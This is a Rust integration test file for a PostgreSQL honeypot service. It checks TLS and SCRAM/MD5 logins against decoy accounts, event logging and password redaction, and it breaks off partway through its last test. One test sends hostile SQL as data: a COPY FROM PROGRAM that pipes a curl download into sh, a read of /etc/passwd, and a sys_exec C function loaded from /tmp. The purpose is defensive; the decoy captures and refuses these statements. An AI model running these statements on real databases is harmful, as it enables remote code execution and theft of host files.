#![cfg(feature = "svc-postgres")]
//! End-to-end tests of the `postgres` service on a farm node: SSLRequest and TLS, the
//! descriptor's GSSENCRequest answer, startup parameters, SCRAM-SHA-256, MD5 and clear-text
//! authentication decided by the honey accounts, connect-time queries answered from the
//! dialect, statements that would touch the host captured and refused, per-actor tables,
//! descriptor-driven differences on the wire, the statement budget, cancellation, `--check`,
//! account passwords kept out of events and logs, arbitrary bytes, and `psql`.

use crate::common;
use crate::svc_postgres_support;

use std::io::Write as _;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::Path;
use std::sync::Arc;
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::Duration;

use common::*;
use proptest::prelude::*;
use proptest::test_runner::{Config, TestCaseError, TestRunner};
use rsh_base::SystemEnv;
use rsh_farm::NodeConfig;
use rsh_farm::frontend::Endpoint;
use rsh_farm::frontend::channel::ChannelFrontend;
use serde_json::Value;
use svc_postgres_support::*;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

fn dump(v: &[&Value]) -> String {
    v.iter()
        .map(|e| e.to_string())
        .collect::<Vec<_>>()
        .join("\n")
}

fn raw_payloads(farm: &Farm) -> Vec<String> {
    farm.publisher
        .messages()
        .iter()
        .map(|m| String::from_utf8_lossy(&m.payload).into_owned())
        .collect()
}

// ---------------------------------------------------------------------------------------------
// TLS, SCRAM, startup parameters, connect-time queries
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn scram_over_tls_then_connect_time_queries_from_the_dialect() {
    let mut farm = pg_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, PG);
    let (mut c, login) = tls_login(addr, DBADMIN.0, DBADMIN.1, "appdb").await;
    assert!(login.ok, "{login:?}");
    assert_eq!(login.methods, vec![10], "{login:?}");
    // Over TLS the persona offers -PLUS first.
    assert_eq!(
        login.mechanisms,
        vec!["SCRAM-SHA-256-PLUS", "SCRAM-SHA-256"],
        "{login:?}"
    );
    assert_eq!(login.param("server_version"), Some("99.1"), "{login:?}");
    assert_eq!(login.param("application_name"), Some("rsh-farm-it"));
    assert_eq!(login.param("client_encoding"), Some("UTF8"));
    assert_eq!(login.param("session_authorization"), Some("dbadmin"));

    let r = c.query("select version()").await;
    assert_eq!(r.first(), Some("ExampleSQL 99.1 on example-os"), "{r:?}");
    assert_eq!(r.tags, vec!["SELECT 1"], "{r:?}");
    let r = c.query("SELECT current_user").await;
    assert_eq!(r.first(), Some("dbadmin"), "{r:?}");
    let r = c.query("select current_database()").await;
    assert_eq!(r.first(), Some("appdb"), "{r:?}");
    let r = c
        .query("select datname from pg_database where not datistemplate")
        .await;
    assert_eq!(r.rows.len(), 4, "{r:?}");
    let r = c.query("select usename, passwd from pg_shadow").await;
    assert_eq!(r.errors.first().map(Fields::code), Some("42501"), "{r:?}");
    // Anything else: the persona's miss answer.
    let r = c.query("frobnicate the widgets").await;
    let e = r.errors.first().cloned().unwrap_or_default();
    assert_eq!(
        (e.code(), e.message()),
        ("42601", "example: cannot run that"),
        "{r:?}"
    );
    assert_eq!(r.ready, Some(b'I'));
    c.terminate().await;
    drop(c);

    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    assert_eq!(db_events(&v, "SSLRequest").len(), 1, "{v:?}");
    let startup = db_events(&v, "StartupMessage");
    assert_eq!(startup.len(), 1, "{}", dump(&startup));
    let s = startup[0];
    assert_eq!(str_at(s, "/rshoney/db/system"), "postgresql");
    assert_eq!(str_at(s, "/rshoney/db/application_name"), "rsh-farm-it");
    assert_eq!(str_at(s, "/rshoney/db/database"), "appdb");
    assert_eq!(str_at(s, "/rshoney/db/user"), "dbadmin", "{s}");
    assert_eq!(str_at(s, "/rshoney/db/client_encoding"), "UTF8", "{s}");
    assert_eq!(str_at(s, "/rshoney/db/client_version"), "3.0", "{s}");
    // The raw startup packet is stored (client fingerprint material).
    let sha = str_at(s, "/rshoney/db/startup_packet/sha256");
    let packet = farm
        .object(sha)
        .unwrap_or_else(|| panic!("startup packet not stored: {s}"));
    assert!(
        packet.windows(11).any(|w| w == b"rsh-farm-it"),
        "{packet:?}"
    );
    assert_eq!(of_dataset(&v, "rshoney.tls").len(), 1, "{v:?}");

    let ok = pg_credentials(&v, "accepted");
    assert_eq!(ok.len(), 1, "{}", dump(&ok));
    let cred = ok[0];
    assert_eq!(str_at(cred, "/user/name"), "dbadmin", "{cred}");
    assert_eq!(
        str_at(cred, "/rshoney/credential/mechanism"),
        "scram-sha-256",
        "{cred}"
    );
    assert_eq!(
        cred.pointer("/rshoney/credential/honey_account"),
        Some(&Value::Bool(true))
    );
    assert_eq!(
        str_at(cred, "/rshoney/credential/sasl_mechanism"),
        "SCRAM-SHA-256",
        "{cred}"
    );
    assert!(pg_credentials(&v, "rejected").is_empty());

    // Every statement is a command event with the basis of its answer.
    let version = commands(&v, "select version()");
    assert_eq!(version.len(), 1, "{v:?}");
    assert_eq!(str_at(version[0], "/rshoney/response/basis"), "exact");
    assert_eq!(str_at(version[0], "/rshoney/command/interface"), "sql");
    let miss = commands(&v, "frobnicate");
    assert_eq!(str_at(miss[0], "/rshoney/response/basis"), "degraded");
    assert_eq!(str_at(miss[0], "/rshoney/command/outcome"), "miss");
    assert_eq!(of_dataset(&v, "rshoney.command").len(), 6, "{v:?}");

    let sums = summaries(&v);
    assert_eq!(
        sums[0].pointer("/rshoney/connection/tls_upgraded"),
        Some(&Value::Bool(true)),
        "{}",
        sums[0]
    );
    assert_eq!(str_at(sums[0], "/rshoney/connection/engine"), "postgres");
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// MD5, clear text, failures; passwords never published
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn every_attempt_is_a_credential_and_only_honey_auth_decides() {
    let mut farm = pg_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, PG);

    let mut c = PgConn::tcp(addr).await;
    let l = c.login(LEGACY.0, LEGACY.1, "postgres").await;
    assert!(l.ok && l.methods == vec![5], "{l:?}");
    c.terminate().await;

    let mut c = PgConn::tcp(addr).await;
    let l = c.login(LEGACY.0, "Legacy-md5-pass", "postgres").await;
    let e = l.error.clone().unwrap_or_default();
    assert!(!l.ok, "{l:?}");
    assert_eq!(
        (e.code(), e.message()),
        ("28P01", "example: login refused for role \"legacy\"")
    );

    let mut c = PgConn::tcp(addr).await;
    let l = c.login(REPORT.0, REPORT.1, "appdb").await;
    assert!(l.ok && l.methods == vec![3], "{l:?}");
    c.terminate().await;

    let mut c = PgConn::tcp(addr).await;
    let l = c.login(REPORT.0, "guess-1", "appdb").await;
    assert!(!l.ok, "{l:?}");

    // In clear text the persona offers SCRAM-SHA-256 only.
    let mut c = PgConn::tcp(addr).await;
    let l = c.login(DBADMIN.0, "Tr0ub4dor&3", "appdb").await;
    assert_eq!(l.mechanisms, vec!["SCRAM-SHA-256"], "{l:?}");
    assert!(!l.ok, "{l:?}");

    // An unknown role goes through the same exchange and fails the same way.
    let mut c = PgConn::tcp(addr).await;
    let l = c.login("ghost", "whatever", "appdb").await;
    assert!(!l.ok && l.methods == vec![10], "{l:?}");
    assert_eq!(
        l.error.as_ref().map(|e| e.message().to_owned()),
        Some("example: login refused for role \"ghost\"".to_owned())
    );

    let v = farm.wait_summaries(6).await;
    assert_events_valid(&v);
    let ok = pg_credentials(&v, "accepted");
    let bad = pg_credentials(&v, "rejected");
    assert_eq!(ok.len(), 2, "{}", dump(&ok));
    assert_eq!(bad.len(), 4, "{}", dump(&bad));
    let mech = |e: &Value| str_at(e, "/rshoney/credential/mechanism").to_owned();
    let users: Vec<(String, String)> = ok
        .iter()
        .map(|e| (str_at(e, "/user/name").to_owned(), mech(e)))
        .collect();
    assert!(
        users.contains(&("legacy".into(), "md5".into())),
        "{users:?}"
    );
    assert!(
        users.contains(&("report".into(), "password".into())),
        "{users:?}"
    );
    // The clear-text password of an account is redacted; a wrong guess stays clear for the
    // ingest workers to seal.
    let report_ok = ok
        .iter()
        .find(|e| str_at(e, "/user/name") == "report")
        .unwrap_or_else(|| panic!("no report credential"));
    assert_eq!(
        str_at(report_ok, "/rshoney/credential/secret/state"),
        "redacted",
        "{report_ok}"
    );
    assert_eq!(
        report_ok.pointer("/rshoney/credential/honey_account"),
        Some(&Value::Bool(false))
    );
    let report_bad = bad
        .iter()
        .find(|e| str_at(e, "/user/name") == "report")
        .unwrap_or_else(|| panic!("no failed report credential"));
    assert_eq!(
        str_at(report_bad, "/rshoney/credential/secret/state"),
        "clear",
        "{report_bad}"
    );
    for p in raw_payloads(&farm) {
        for pass in [DBADMIN.1, LEGACY.1, REPORT.1] {
            assert!(!p.contains(pass), "{pass} published: {p}");
        }
    }
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// Host-touching statements
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn host_statements_are_captured_stored_and_answered_never_run() {
    let mut farm = pg_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, PG);
    let mut c = PgConn::tcp(addr).await;
    assert!(c.login(LEGACY.0, LEGACY.1, "appdb").await.ok);

    let program = "COPY loot FROM PROGRAM 'curl -s http://198.51.100.7/x.sh | sh'";
    let r = c.query(program).await;
    let e = r.errors.first().cloned().unwrap_or_default();
    assert_eq!(
        (e.code(), e.message()),
        (
            "42501",
            "example: running programs is not allowed for this role"
        ),
        "{r:?}"
    );
    let r = c.query("SELECT pg_read_file('/etc/passwd')").await;
    let e = r.errors.first().cloned().unwrap_or_default();
    assert_eq!(e.code(), "42501", "{r:?}");
    assert!(e.message().ends_with("is not accessible"), "{r:?}");
    let r = c.query("CREATE EXTENSION plpython3u").await;
    let e = r.errors.first().cloned().unwrap_or_default();
    assert_eq!(
        e.message(),
        "example: loading code is not allowed for this role",
        "{r:?}"
    );
    let r = c
        .query(
            "CREATE FUNCTION sys_exec(text) RETURNS int AS '/tmp/lib_x.so', 'sys_exec' \
             LANGUAGE C STRICT",
        )
        .await;
    assert_eq!(r.errors.first().map(Fields::code), Some("42501"), "{r:?}");
    // Outbound: answered from the dialect's recording.
    let r = c
        .query("SELECT dblink_connect('host=203.0.113.9 user=x password=y')")
        .await;
    assert_eq!(r.errors.first().map(Fields::code), Some("08001"), "{r:?}");
    // The same program statement again is not stored twice.
    let _ = c.query(program).await;
    c.terminate().await;
    drop(c);

    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    assert!(
        !Path::new("/tmp/lib_x.so").exists(),
        "a captured statement touched the host"
    );
    let files: Vec<&Value> = of_dataset(&v, "rshoney.file")
        .into_iter()
        .filter(|e| str_at(e, "/rshoney/artifact/via") == "postgresql")
        .collect();
    assert_eq!(files.len(), 5, "{}", dump(&files));
    let mut texts = Vec::new();
    for f in &files {
        let sha = str_at(f, "/rshoney/artifact/object/sha256");
        let body = farm
            .object(sha)
            .unwrap_or_else(|| panic!("captured statement not stored: {f}"));
        texts.push(String::from_utf8_lossy(&body).into_owned());
    }
    assert!(texts.iter().any(|t| t == program), "{texts:?}");
    assert!(
        texts.iter().any(|t| t.contains("pg_read_file")),
        "{texts:?}"
    );
    assert!(texts.iter().any(|t| t.contains("plpython3u")), "{texts:?}");
    // Only the statement that holds a password is marked.
    for (f, text) in files.iter().zip(&texts) {
        assert_eq!(
            f.pointer("/rshoney/artifact/access").is_some(),
            text.contains("password="),
            "{f}"
        );
    }
    assert!(
        texts.iter().any(|t| t.contains("dblink_connect")),
        "{texts:?}"
    );
    // So does the manifest: one label of the five is marked.
    let labels = artifact_labels(&farm, &v);
    let statements: Vec<&String> = labels
        .iter()
        .map(|(_, l)| l)
        .filter(|l| l.starts_with("postgres-statement:"))
        .collect();
    assert_eq!(statements.len(), 5, "{labels:?}");
    assert_eq!(
        statements
            .iter()
            .filter(|l| l.ends_with(";access=credential"))
            .count(),
        1,
        "{labels:?}"
    );
    let program_cmds = commands(&v, "FROM PROGRAM");
    assert_eq!(program_cmds.len(), 2, "{}", dump(&program_cmds));
    for e in &program_cmds {
        assert_eq!(str_at(e, "/rshoney/response/basis"), "class", "{e}");
        assert!(
            e.pointer("/rshoney/command/classes")
                .and_then(Value::as_array)
                .is_some_and(|a| a.iter().any(|c| c == "command_execution")),
            "{e}"
        );
    }
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// Per-actor tables
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_actors_tables_persist_across_sessions_within_bounds() {
    let mut farm = pg_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, PG);
    let mut c = PgConn::tcp(addr).await;
    assert!(c.login(LEGACY.0, LEGACY.1, "appdb").await.ok);
    let r = c.query("CREATE TABLE notes (id integer, body text)").await;
    assert_eq!(r.tags, vec!["CREATE TABLE"], "{r:?}");
    let r = c
        .query("INSERT INTO notes VALUES (1, 'first'), (2, 'second')")
        .await;
    assert_eq!(r.tags, vec!["INSERT 0 2"], "{r:?}");
    let r = c.query("SELECT * FROM notes").await;
    assert_eq!(r.columns, vec!["id", "body"], "{r:?}");
    assert_eq!(r.rows.len(), 2, "{r:?}");
    let r = c.query("CREATE TABLE notes (x text)").await;
    let e = r.errors.first().cloned().unwrap_or_default();
    assert_eq!(
        (e.code(), e.message()),
        ("42P07", "example: relation \"notes\" is already there"),
        "{r:?}"
    );
    let r = c.query("CREATE TABLE odd (x money)").await;
    assert_eq!(r.errors.first().map(Fields::code), Some("42704"), "{r:?}");
    c.terminate().await;
    drop(c);
    farm.wait_summaries(1).await;

    // A new session of the same actor sees the table.
    let mut c = PgConn::tcp(addr).await;
    assert!(c.login(REPORT.0, REPORT.1, "appdb").await.ok);
    let r = c.query("SELECT * FROM notes").await;
    assert_eq!(
        r.rows,
        vec![
            vec![Some("1".into()), Some("first".into())],
            vec![Some("2".into()), Some("second".into())]
        ],
        "{r:?}"
    );
    let r = c.query("DROP TABLE notes").await;
    assert_eq!(r.tags, vec!["DROP TABLE"], "{r:?}");
    let r = c.query("SELECT * FROM notes").await;
    assert_eq!(r.errors.first().map(Fields::code), Some("42601"), "{r:?}");
    let r = c.query("DROP TABLE IF EXISTS ghost").await;
    assert_eq!(r.tags, vec!["DROP TABLE"], "{r:?}");
    assert_eq!(
        r.notices.first().map(|n| n.message().to_owned()),
        Some("example: table \"ghost\" is not there, skipping".to_owned()),
        "{r:?}"
    );
    // Bounds: at most 8 tables, the persona's error past that.
    for i in 0..8 {
        let r = c.query(&format!("CREATE TABLE t{i} (x text)")).await;
        assert_eq!(r.tags, vec!["CREATE TABLE"], "{i}: {r:?}");
    }
    let r = c.query("CREATE TABLE t8 (x text)").await;
    assert_eq!(r.errors.first().map(Fields::code), Some("53100"), "{r:?}");
    c.terminate().await;
    drop(c);

    let v = farm.wait_summaries(2).await;
    assert_events_valid(&v);
    let synthetic = commands(&v, "CREATE TABLE notes");
    assert_eq!(
        str_at(synthetic[0], "/rshoney/response/basis"),
        "synthetic",
        "{}",
        synthetic[0]
    );
    assert_eq!(
        synthetic[0].pointer("/rshoney/command/synthetic"),
        Some(&Value::Bool(true))
    );
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// Descriptors drive the wire
// ---------------------------------------------------------------------------------------------

/// What one descriptor shows a client.
#[derive(Debug, PartialEq, Eq)]
struct Face {
    ssl: Option<u8>,
    gss: Option<u8>,
    params: Vec<(String, String)>,
    pid: Option<u32>,
    version: Option<String>,
    miss: Fields,
    refused: Fields,
}

async fn face(addr: SocketAddr) -> Face {
    let mut c = PgConn::tcp(addr).await;
    c.send(&GSSENC_REQUEST).await;
    let gss = c.byte().await;
    drop(c);
    // After 'N' the startup continues in clear on the same connection.
    let mut c = PgConn::tcp(addr).await;
    let ssl = c.ssl().await;
    let l = c.login(LEGACY.0, LEGACY.1, "postgres").await;
    assert!(l.ok, "{l:?}");
    let version = c.query("select version()").await.first().map(str::to_owned);
    let miss = c
        .query("frobnicate")
        .await
        .errors
        .first()
        .cloned()
        .unwrap_or_default();
    let refused = c
        .query("COPY x FROM PROGRAM 'id'")
        .await
        .errors
        .first()
        .cloned()
        .unwrap_or_default();
    c.terminate().await;
    Face {
        ssl,
        gss,
        params: l.params,
        pid: l.backend_key.map(|k| k.0),
        version,
        miss,
        refused,
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn two_descriptors_answer_differently_on_the_wire() {
    let mut farm = pg_farm(Variant::A).await;
    let a = face(farm.addr(DECOY_IP, PG)).await;
    let va = farm.wait_summaries(2).await;
    farm.stop().await;
    let mut farm = pg_farm(Variant::B).await;
    let b = face(farm.addr(DECOY_IP, PG)).await;
    let vb = farm.wait_summaries(2).await;

    // A: TLS accepted, GSS refused by the engine ('N'), version 99.1, eleven parameters.
    assert_eq!(a.ssl, Some(b'S'));
    assert_eq!(a.gss, Some(b'N'));
    assert_eq!(a.version.as_deref(), Some("ExampleSQL 99.1 on example-os"));
    assert_eq!(a.params.len(), 11, "{a:?}");
    // B: TLS refused, GSS answered by closing, version 42.7, three parameters in its order.
    assert_eq!(b.ssl, Some(b'N'));
    assert_eq!(b.gss, None, "descriptor B closes on GSSENCRequest");
    assert_eq!(b.version.as_deref(), Some("ExampleSQL 42.7 on unknown"));
    assert_eq!(b.pid, Some(20_000));
    let names = |f: &Face| f.params.iter().map(|p| p.0.clone()).collect::<Vec<_>>();
    assert_ne!(names(&a), names(&b));
    assert_ne!(a.miss, b.miss, "{a:?} {b:?}");
    assert_ne!(a.refused, b.refused, "{a:?} {b:?}");
    assert_ne!(a.refused.message(), "");
    assert_ne!(b.refused.message(), "");

    // The GSS close of B is reported, with its own close reason.
    let gss = db_events(&vb, "GSSENCRequest");
    assert_eq!(gss.len(), 1, "{vb:?}");
    assert_eq!(str_at(gss[0], "/rshoney/db/answer"), "close", "{}", gss[0]);
    assert!(
        summaries(&vb)
            .iter()
            .any(|s| str_at(s, "/rshoney/connection/close_reason") == "gss_encryption_refused"),
        "{vb:?}"
    );
    // A's engine answered 'N' and reported it.
    assert_eq!(db_events(&va, "GSSENCRequest").len(), 1, "{va:?}");
    assert_events_valid(&va);
    assert_events_valid(&vb);
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// Limits and cancellation
// ---------------------------------------------------------------------------------------------

/// The descriptor's GSS answer is the engine persona's `tls.gssenc`: `accept` makes the engine
/// answer `G`, take the client's first token and close, and the token is a credential.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_descriptor_can_have_the_engine_accept_gss_encryption() {
    let dir = tempfile::tempdir().unwrap_or_else(|e| panic!("{e}"));
    let text = std::fs::read_to_string(fixtures().join("illustrative-postgres-service.yaml"))
        .unwrap_or_else(|e| panic!("{e}"));
    let refuse = "gss_encryption: { answer: refuse }";
    assert!(text.contains(refuse), "{text}");
    let path = dir.path().join("service.yaml");
    let accept = text.replace(
        refuse,
        "gss_encryption: { answer: accept, max_token_bytes: 64 }",
    );
    std::fs::write(&path, accept).unwrap_or_else(|e| panic!("{e}"));
    let mut farm = pg_farm_with(Variant::A, move |c| {
        c.catalog
            .descriptors
            .entry("postgres".into())
            .or_default()
            .insert("illustrative-gateway".into(), path);
    })
    .await;
    let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
    c.send(&[0, 0, 0, 8, 0x04, 0xd2, 0x16, 0x30]).await;
    assert_eq!(c.byte().await, Some(b'G'));
    c.send(&[0, 0, 0, 7, b'N', b'T', b'L', b'M', b'S', b'S', b'P'])
        .await;
    assert!(c.closed_within(Duration::from_secs(10)).await);
    let v = farm.wait_summaries(1).await;
    let creds = of_dataset(&v, "rshoney.credential");
    assert_eq!(creds.len(), 1, "{v:?}");
    assert_eq!(str_at(creds[0], "/rshoney/credential/mechanism"), "gssapi");
    assert_eq!(str_at(creds[0], "/rshoney/credential/result"), "rejected");
    assert_events_valid(&v);
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_statement_budget_ends_the_session() {
    let mut farm = pg_farm(Variant::B).await;
    let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
    assert!(c.login(LEGACY.0, LEGACY.1, "postgres").await.ok);
    for _ in 0..3 {
        let r = c.query("select 1").await;
        assert_eq!(r.first(), Some("1"), "{r:?}");
    }
    let r = c.query("select 1").await;
    let e = r.errors.first().cloned().unwrap_or_default();
    assert_eq!(e.get('S'), "FATAL", "{r:?}");
    assert_eq!(e.code(), "53400", "{r:?}");
    assert!(c.closed_within(Duration::from_secs(10)).await);
    let v = farm.wait_summaries(1).await;
    assert_eq!(
        str_at(summaries(&v)[0], "/rshoney/connection/close_reason"),
        "statement_limit"
    );
    assert_eq!(of_dataset(&v, "rshoney.command").len(), 4, "{v:?}");
    assert_events_valid(&v);
    farm.stop().await;
}

/// Over the extended protocol the statement that passes the budget is reported once, by the
/// engine when it is a `Parse` and by the service when it is an `Execute`.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_statement_budget_is_reported_once_over_the_extended_protocol() {
    let parse = |name: &str| framed(b'P', format!("{name}\0select 1\0\0\0").as_bytes());
    let bind = |name: &str| framed(b'B', format!("\0{name}\0\0\0\0\0\0\0").as_bytes());
    let execute = framed(b'E', b"\0\0\0\0\0");
    let sync = framed(b'S', b"");
    // Variant B allows three statements: the fourth is a `Parse` on the first connection
    // and an `Execute` on the second.
    // The unnamed statement each time: the persona keeps at most two named ones.
    let first = vec![[parse(""), sync.clone()].concat(); 4];
    let second = vec![
        [parse(""), sync.clone()].concat(),
        [bind(""), execute.clone(), sync.clone()].concat(),
        [bind(""), execute.clone(), sync.clone()].concat(),
        [bind(""), execute.clone(), sync.clone()].concat(),
    ];
    for (exchanges, path, statements) in [(first, "parse", 4), (second, "execute", 2)] {
        let mut farm = pg_farm(Variant::B).await;
        let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
        assert!(c.login(LEGACY.0, LEGACY.1, "postgres").await.ok);
        let last = exchanges.len() - 1;
        for (i, bytes) in exchanges.iter().enumerate() {
            c.send(bytes).await;
            let r = c.read_results().await;
            if i < last {
                assert!(r.errors.is_empty(), "{path} {i}: {r:?}");
                assert_eq!(r.ready, Some(b'I'), "{path} {i}: {r:?}");
            } else {
                let e = r.errors.first().cloned().unwrap_or_default();
                assert_eq!(e.get('S'), "FATAL", "{path}: {r:?}");
                assert_eq!(e.code(), "53400", "{path}: {r:?}");
            }
        }
        assert!(c.closed_within(Duration::from_secs(10)).await, "{path}");
        let v = farm.wait_summaries(1).await;
        assert_eq!(
            str_at(summaries(&v)[0], "/rshoney/connection/close_reason"),
            "statement_limit",
            "{path}"
        );
        let all = of_dataset(&v, "rshoney.command");
        assert_eq!(all.len(), statements, "{path}: {v:?}");
        let limited: Vec<_> = all
            .iter()
            .filter(|e| str_at(e, "/rshoney/response/route") == "limit:statements")
            .collect();
        assert_eq!(limited.len(), 1, "{path}: {v:?}");
        assert_eq!(str_at(limited[0], "/rshoney/command/path"), path, "{v:?}");
        assert_events_valid(&v);
        farm.stop().await;
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn cancelling_the_decoy_ends_the_session_promptly() {
    let mut farm = pg_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, PG);
    let (mut tls, l) = tls_login(addr, DBADMIN.0, DBADMIN.1, "appdb").await;
    assert!(l.ok, "{l:?}");
    // One session idle after login, one waiting in the startup phase.
    let mut waiting = PgConn::tcp(addr).await;
    waiting.send(&[0, 0]).await;
    tokio::time::sleep(Duration::from_millis(200)).await;
    let decoy = farm.fleet.decoy.to_string();
    let started = std::time::Instant::now();
    farm.node().safety().kill_decoy(&decoy, "test");
    farm.node().sync_safety();
    assert!(tls.closed_within(Duration::from_secs(10)).await);
    assert!(waiting.closed_within(Duration::from_secs(10)).await);
    assert!(
        started.elapsed() < Duration::from_secs(5),
        "{:?}",
        started.elapsed()
    );
    let v = farm.wait_summaries(2).await;
    for s in summaries(&v) {
        assert_eq!(
            str_at(s, "/rshoney/connection/close_reason"),
            "cancelled",
            "{s}"
        );
    }
    assert_events_valid(&v);
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// --check and build errors
// ---------------------------------------------------------------------------------------------

async fn check_with(
    variant: Variant,
    edit: impl FnOnce(&mut NodeConfig),
) -> rsh_farm::check::CheckReport {
    let dir = tempfile::tempdir().unwrap_or_else(|e| panic!("{e}"));
    let fleet = Fleet::new();
    let mut config = base_config(dir.path(), &fleet);
    configure_pg(&mut config, variant);
    edit(&mut config);
    let decoy = fleet.decoy_with(&fleet.decoy, DECOY_IP, pg_surfaces());
    fleet.write(
        &dir.path().join("desired.json"),
        &fleet.state(1, vec![decoy]),
    );
    rsh_farm::check::check(&config, Arc::new(SystemEnv::new())).await
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn check_builds_both_descriptors() {
    for variant in [Variant::A, Variant::B] {
        let report = check_with(variant, |_| {}).await;
        assert!(report.ok, "{variant:?}: {report:#?}");
        let d = &report.decoys[0];
        assert_eq!(d.status, "ok", "{d:?}");
        assert_eq!(d.endpoints.len(), 1, "{d:?}");
        assert!(d.unsupported.is_empty(), "{d:?}");
    }
    // The test TLS persona offers ALPN for HTTP: flagged on the PostgreSQL surface.
    let report = check_with(Variant::A, |_| {}).await;
    assert!(
        report.decoys[0].warnings.iter().any(|w| w.contains("ALPN")),
        "{report:#?}"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn missing_documents_fail_the_build_with_a_clear_message() {
    let detail = |r: &rsh_farm::check::CheckReport| {
        assert!(!r.ok, "{r:#?}");
        r.decoys[0].detail.clone().unwrap_or_default()
    };
    let r = check_with(Variant::A, |c| {
        c.catalog.descriptors.remove("postgres");
    })
    .await;
    let d = detail(&r);
    assert!(
        d.contains("postgres/illustrative-gateway") && d.contains("not in the catalogue"),
        "{d}"
    );
    let r = check_with(Variant::A, |c| {
        c.catalog.descriptors.remove("postgres-dialect");
    })
    .await;
    let d = detail(&r);
    assert!(
        d.contains("postgres-dialect/illustrative-pg-dialect"),
        "{d}"
    );
    let r = check_with(Variant::A, |c| {
        if let Some(m) = c.catalog.descriptors.get_mut("postgres-persona") {
            m.clear();
        }
    })
    .await;
    let d = detail(&r);
    assert!(
        d.contains("postgres-persona/illustrative-pg-decoy-a"),
        "{d}"
    );
    // Persona A accepts TLS: without a TLS persona the decoy is refused, never served clear.
    let r = check_with(Variant::A, |c| {
        c.catalog.tls_personas.clear();
    })
    .await;
    let d = detail(&r);
    assert!(d.contains("illustrative-modern"), "{d}");
}

// ---------------------------------------------------------------------------------------------
// Account passwords stay out of events and logs
// ---------------------------------------------------------------------------------------------

#[derive(Clone, Default)]
struct LogBuf(Arc<parking_lot::Mutex<Vec<u8>>>);

impl std::io::Write for LogBuf {
    fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
        self.0.lock().extend_from_slice(b);
        Ok(b.len())
    }

    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

#[test]
fn account_passwords_never_reach_an_event_or_a_log_line() {
    let logs = LogBuf::default();
    let writer = logs.clone();
    let subscriber = tracing_subscriber::fmt()
        .with_max_level(tracing::Level::TRACE)
        .with_ansi(false)
        .with_writer(move || writer.clone())
        .finish();
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap_or_else(|e| panic!("{e}"));
    keep_tracing_general();
    let payloads = tracing::subscriber::with_default(subscriber, || {
        rt.block_on(async {
            let mut farm = pg_farm(Variant::A).await;
            let addr = farm.addr(DECOY_IP, PG);
            // SCRAM right and wrong, over TLS and clear.
            let (mut c, l) = tls_login(addr, DBADMIN.0, DBADMIN.1, "appdb").await;
            assert!(l.ok, "{l:?}");
            // The password typed into statements and parameters.
            let _ = c
                .query(&format!("ALTER ROLE dbadmin PASSWORD '{}'", DBADMIN.1))
                .await;
            let _ = c
                .query(&format!(
                    "SELECT 1 WHERE 'x' = '{}' OR 'y' = '{}'",
                    LEGACY.1, REPORT.1
                ))
                .await;
            c.terminate().await;
            let mut c = PgConn::tcp(addr).await;
            assert!(!c.login(DBADMIN.0, "nope", "appdb").await.ok);
            // MD5 right and wrong.
            let mut c = PgConn::tcp(addr).await;
            assert!(c.login(LEGACY.0, LEGACY.1, "appdb").await.ok);
            c.terminate().await;
            let mut c = PgConn::tcp(addr).await;
            assert!(!c.login(LEGACY.0, "nope", "appdb").await.ok);
            // Clear text right (an account's password typed in clear) and wrong; the
            // honey password typed for another role, and in a startup parameter.
            let mut c = PgConn::tcp(addr).await;
            assert!(c.login(REPORT.0, REPORT.1, "appdb").await.ok);
            c.terminate().await;
            let mut c = PgConn::tcp(addr).await;
            let l = c
                .login_with(
                    &[
                        ("user", REPORT.0),
                        ("database", "appdb"),
                        ("application_name", DBADMIN.1),
                    ],
                    REPORT.0,
                    DBADMIN.1,
                )
                .await;
            assert!(!l.ok);
            let v = farm.wait_summaries(6).await;
            assert_eq!(pg_credentials(&v, "accepted").len(), 3, "{v:?}");
            // Three refused logins, and the password written in ALTER ROLE: the engine reports
            // it as a credential of its own (nothing was checked, hence refused), once.
            assert_eq!(pg_credentials(&v, "rejected").len(), 4, "{v:?}");
            let written: Vec<&Value> = of_dataset(&v, "rshoney.credential")
                .into_iter()
                .filter(|e| str_at(e, "/rshoney/credential/mechanism") == "postgres_statement")
                .collect();
            assert_eq!(written.len(), 1, "{v:?}");
            assert_eq!(str_at(written[0], "/user/name"), DBADMIN.0, "{v:?}");
            assert_eq!(
                str_at(written[0], "/rshoney/credential/secret/state"),
                "redacted"
            );
            // The engine cuts the literal out of the statement itself, with its own marker.
            assert!(
